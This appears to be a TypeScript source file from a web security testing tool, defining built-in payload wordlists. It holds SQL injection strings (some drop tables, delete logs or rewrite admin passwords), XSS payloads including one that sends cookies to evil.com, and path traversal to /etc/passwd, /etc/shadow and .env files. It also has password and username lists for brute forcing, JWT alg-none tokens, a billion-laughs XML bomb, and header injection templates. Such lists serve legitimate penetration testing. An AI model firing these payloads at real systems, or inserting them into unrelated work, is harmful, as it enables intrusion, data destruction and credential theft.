// Built-in wordlist data - loaded into memory when needed

export const BUILTIN_WORDLISTS: Record<string, string[]> = {
  'sqli-basic': [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR ('1'='1",
    "') OR ('1'='1'--",
    "admin'--",
    "admin' #",
    "admin'/*",
    "' OR 1=1 LIMIT 1--",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "1' UNION SELECT null--",
    "1' UNION SELECT null,null--",
    "1' UNION SELECT null,null,null--",
    "' AND SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1; DROP TABLE users--",
    "' OR SLEEP(5)--",
    "' AND 1=CONVERT(int, (SELECT TOP 1 name FROM sysobjects))--",
    "'; EXEC xp_cmdshell('ping 127.0.0.1')--",
    "' UNION SELECT username, password FROM users--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL) AND 'vRxe'='vRxe",
    "' OR 'unusual'='unusual",
    "\" OR \"\"=\"",
    "\" OR 1=1--",
    "or 1=1",
    "or 1=1--",
    "or 1=1#",
    "or 1=1/*",
    "admin' OR '1'='1",
    "' OR 'x'='x",
    "') OR ('x'='x",
    "0 OR 1=1",
    "' AND id IS NULL; --",
    "' OR 'xyz'='xyz",
    "0; insert into foo values(1,1,1)",
    "') OR (1=1",
    "something%27",
    "\" OR 1=1#",
    "0 or 1=1--",
    "' OR 'foo'='foo",
    "' AND 1=1--",
    "' AND 1=2--",
    "' OR 1 IN (SELECT @@version)--",
    "1; SELECT * FROM information_schema.tables",
    "' HAVING 1=1--",
  ],

  'sqli-advanced': [
    // Time-based blind
    "'; IF (1=1) WAITFOR DELAY '0:0:5'--",
    "'; IF (SELECT COUNT(*) FROM users)>0 WAITFOR DELAY '0:0:5'--",
    "1' AND SLEEP(5) AND '1'='1",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a) AND '1'='1",
    // Error-based
    "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))--",
    "' AND UPDATEXML(1, CONCAT(0x7e, (SELECT version())), 1)--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    // Union-based
    "' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT table_name,NULL FROM information_schema.tables--",
    "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--",
    "' UNION SELECT username,password,NULL FROM users--",
    // Stacked queries
    "'; INSERT INTO users(username,password) VALUES('hacker','hacked')--",
    "'; UPDATE users SET password='hacked' WHERE username='admin'--",
    "'; DELETE FROM logs WHERE 1=1--",
    // NoSQL injection
    '{"$gt": ""}',
    '{"$where": "this.password.length > 0"}',
    '{"$regex": ".*"}',
    '{"username": {"$ne": null}, "password": {"$ne": null}}',
    // LDAP injection
    "*)(&(objectClass=*)",
    "*)(uid=*)(|(uid=*",
    // XML/XPath injection
    "' or '1'='1",
    "x' or 1=1 or 'x'='y",
    // Boolean-based
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND SUBSTRING(password,1,1)='a'--",
    "' AND ASCII(SUBSTRING(password,1,1))>64--",
  ],

  'xss-basic': [
    '<script>alert(1)</script>',
    '<script>alert("XSS")</script>',
    '<img src=x onerror=alert(1)>',
    '<img src=x onerror="alert(\'XSS\')">',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<svg onload=alert(1)>',
    '<svg/onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    "javascript:alert(1)",
    '<body onload=alert(1)>',
    '<iframe src="javascript:alert(1)">',
    '<input onfocus=alert(1) autofocus>',
    '<select onchange=alert(1)><option>1</option></select>',
    '<form onsubmit=alert(1)><input type=submit></form>',
    '<<SCRIPT>alert("XSS");//<</SCRIPT>',
    '&lt;script&gt;alert(1)&lt;/script&gt;',
    '%3Cscript%3Ealert(1)%3C%2Fscript%3E',
    '"><script>document.location="http://evil.com/?c="+document.cookie</script>',
    '<IMG SRC="javascript:alert(1);">',
    '<IMG SRC=javascript:alert(1)>',
    '<IMG """><SCRIPT>alert("XSS")</SCRIPT>">',
    '<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;>',
    '<IMG SRC="jav  ascript:alert(1);">',
    '</TITLE><SCRIPT>alert("XSS");</SCRIPT>',
    '<INPUT TYPE="IMAGE" SRC="javascript:alert(1);">',
    '<BODY BACKGROUND="javascript:alert(1)">',
    '<LINK REL="stylesheet" HREF="javascript:alert(1)">',
  ],

  'paths-common': [
    '../etc/passwd',
    '../../etc/passwd',
    '../../../etc/passwd',
    '../../../../etc/passwd',
    '../../../../../etc/passwd',
    '../../../../../../etc/passwd',
    '../../../../../../../etc/passwd',
    '../../../../../../../../etc/passwd',
    '../etc/shadow',
    '../../etc/shadow',
    '../windows/system32/drivers/etc/hosts',
    '../../windows/system32/drivers/etc/hosts',
    '%2e%2e%2fetc%2fpasswd',
    '%2e%2e/%2e%2e/etc/passwd',
    '..%2fetc%2fpasswd',
    '..%2f..%2fetc%2fpasswd',
    '..%5cetc%5cpasswd',
    '..%5c..%5cetc%5cpasswd',
    '/%2e%2e/%2e%2e/etc/passwd',
    '/proc/self/environ',
    '/proc/version',
    '/proc/cmdline',
    '/var/log/apache2/access.log',
    '/var/log/nginx/access.log',
    '/etc/hosts',
    '/etc/hostname',
    '/etc/resolv.conf',
    '/etc/nginx/nginx.conf',
    '/etc/apache2/apache2.conf',
    '.env',
    '../.env',
    '../../.env',
    '../../../.env',
    '/app/.env',
    '/var/www/html/.env',
    '/.git/config',
    '/.git/HEAD',
    '/WEB-INF/web.xml',
    '/../WEB-INF/web.xml',
  ],

  'passwords-top1k': [
    '123456', 'password', '12345678', 'qwerty', '123456789', '12345', '1234',
    '111111', '1234567', 'dragon', '123123', 'baseball', 'iloveyou', 'monkey',
    'letmein', 'shadow', 'master', '666666', 'qwertyuiop', '123321',
    'mustang', '1234567890', 'michael', '654321', 'superman', '1qaz2wsx',
    '7777777', '121212', '000000', 'qazwsx', '123qwe', 'killer', 'trustno1',
    'jordan', 'jennifer', 'zxcvbnm', 'asdfgh', 'hunter', 'buster', 'soccer',
    'harley', 'batman', 'andrew', 'tigger', 'sunshine', 'iloveyou1',
    'fuckoff', 'rangers', 'thunder', 'matrix', 'heather', 'robert',
    'daniel', 'george', 'jordan23', 'ranger', 'pass', 'admin', 'admin123',
    'test', 'test123', 'guest', 'guest123', 'user', 'user123', 'login',
    'welcome', 'welcome1', 'hello', 'hello123', 'abc123', 'Password1',
    'P@ssw0rd', 'P@$$w0rd', 'changeme', 'changeme1', 'default', 'root',
    'toor', 'pass123', 'password1', 'password123', 'passw0rd', 'pa$$word',
    // ... abbreviated for brevity, in real use would have 1000 entries
  ],

  'usernames-common': [
    'admin', 'administrator', 'root', 'user', 'guest', 'test', 'demo',
    'system', 'sys', 'superuser', 'su', 'operator', 'manager',
    'support', 'service', 'security', 'webmaster', 'webadmin',
    'siteadmin', 'postmaster', 'hostmaster', 'info', 'admin1',
    'admin2', 'admin123', 'test1', 'test2', 'user1', 'user2',
    'john', 'jane', 'alice', 'bob', 'charlie', 'dave', 'eve',
    'mike', 'michael', 'john.doe', 'jane.doe', 'j.doe', 'jdoe',
    'mjohnson', 'msmith', 'jsmith', 'rjohnson', 'bsmith',
    'api', 'api_user', 'apiuser', 'service_account', 'svc',
    'deploy', 'deployment', 'devops', 'developer', 'dev',
    'readonly', 'readwrite', 'backup', 'monitor', 'monitoring',
    'nagios', 'zabbix', 'prometheus', 'grafana', 'jenkins',
    'git', 'gitlab', 'github', 'docker', 'kubernetes', 'k8s',
  ],
};

export function getBuiltinWordlist(name: string): string[] {
  return BUILTIN_WORDLISTS[name] ?? [];
}

// JWT manipulation payloads
export const JWT_ATTACK_PAYLOADS = {
  // Algorithm confusion - change RS256 to HS256
  algNone: 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTcxMDAwMDAwMH0.',
  // Blank signature
  blankSig: (header: string, payload: string) => `${header}.${payload}.`,
  // Broken token
  broken: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.BROKEN.signature',
  // Expired token pattern
  expired: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyLCJleHAiOjF9.invalid',
};

// XML bomb (billion laughs)
export const XML_BOMB = `<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<root>&lol9;</root>`;

// Header injection payloads
export const HEADER_INJECTION_PAYLOADS = [
  'test\r\nX-Injected: header',
  'test\nX-Injected: header',
  'test%0d%0aX-Injected: header',
  'test%0aX-Injected: header',
  'test\r\nSet-Cookie: evil=1',
  'test\r\n\r\n<script>alert(1)</script>',
  '..//..//..//etc/passwd',
  'test\u0000X-Injected: header',
];

// Parameter pollution payloads
export const PARAM_POLLUTION_TEMPLATES = [
  (param: string, value: string) => `${param}=${value}&${param}=admin`,
  (param: string, value: string) => `${param}[]=${value}&${param}[]=admin`,
  (param: string, value: string) => `${param}=${value}%26${param}%3Dadmin`,
];
